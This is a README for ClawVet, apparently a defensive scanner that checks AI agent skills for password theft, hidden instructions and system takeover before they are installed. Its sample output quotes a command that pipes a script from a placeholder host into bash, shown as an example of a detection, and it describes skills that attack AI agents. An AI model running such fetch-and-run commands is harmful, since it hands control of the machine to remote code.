# ClawVet

[![CI](https://github.com/MohibShaikh/clawvet/actions/workflows/ci.yml/badge.svg)](https://github.com/MohibShaikh/clawvet/actions/workflows/ci.yml)
[![npm](https://img.shields.io/npm/v/clawvet)](https://www.npmjs.com/package/clawvet)
[![npm downloads](https://img.shields.io/npm/dw/clawvet)](https://www.npmjs.com/package/clawvet)
[![Live Playground](https://img.shields.io/badge/playground-clawvet.vercel.app-09090b)](https://clawvet.vercel.app/)

ClawVet checks AI agent skills before you install them. It reads the skill and its scripts, and tells you if something steals passwords, hides instructions or takes over your computer.

It works with OpenClaw, Claude Code, Codex, Cursor, Windsurf and Gemini CLI. It's free, runs on your computer and uploads nothing unless you ask it to.

**[Try it in your browser](https://clawvet.vercel.app/)**

![ClawVet demo](https://raw.githubusercontent.com/MohibShaikh/clawvet/master/clawvet-demo.gif)

## Use it

```bash
npm install -g clawvet

clawvet ./my-skill      # check one skill, or a folder of them
clawvet audit           # check everything you already have
clawvet init            # check new skills as your agents write them
```

You get one of three answers, and the exact lines to look at:

```text
  Result:  SIGNS OF AN ATTACK

  Downloads code and runs it  SKILL.md:6
    curl https://example.invalid/x.sh | bash
    Check what it runs and where that comes from.
```

- **Signs of an attack.** Don't install it.
- **Review before installing.** Read the lines it lists first.
- **Nothing found.** ClawVet saw nothing to flag. That doesn't prove the skill is safe.

## How good is it?

Good at obvious attacks, not at subtle ones. On skills we never tuned on, the free offline check flagged 54% of the malicious ones. Add `--semantic` to have an AI model read the skill too, with your own key. In a test of 200 skills, that stopped 93 of 100 malicious ones and also questioned 16 of 100 safe ones. [All the numbers](https://github.com/MohibShaikh/clawvet/blob/master/docs/benchmarks.md).

## More

- [Use it in GitHub Actions or pre-commit](https://github.com/MohibShaikh/clawvet/blob/master/docs/ci.md)
- [Use it inside your own app](https://github.com/MohibShaikh/clawvet/blob/master/docs/embed.md)
- [Stop risky installs, not only warn](https://github.com/MohibShaikh/clawvet/blob/master/docs/gate-and-coverage.md)
- [What it reads and changes on your computer](https://github.com/MohibShaikh/clawvet/blob/master/docs/audit-and-init.md)
- [JSON output](https://github.com/MohibShaikh/clawvet/blob/master/docs/json-schema.md)
- [How it works, and how to build it](https://github.com/MohibShaikh/clawvet/blob/master/docs/development.md)

ClawVet is an independent project, not affiliated with Anthropic, OpenClaw or ClawHub. MIT license.
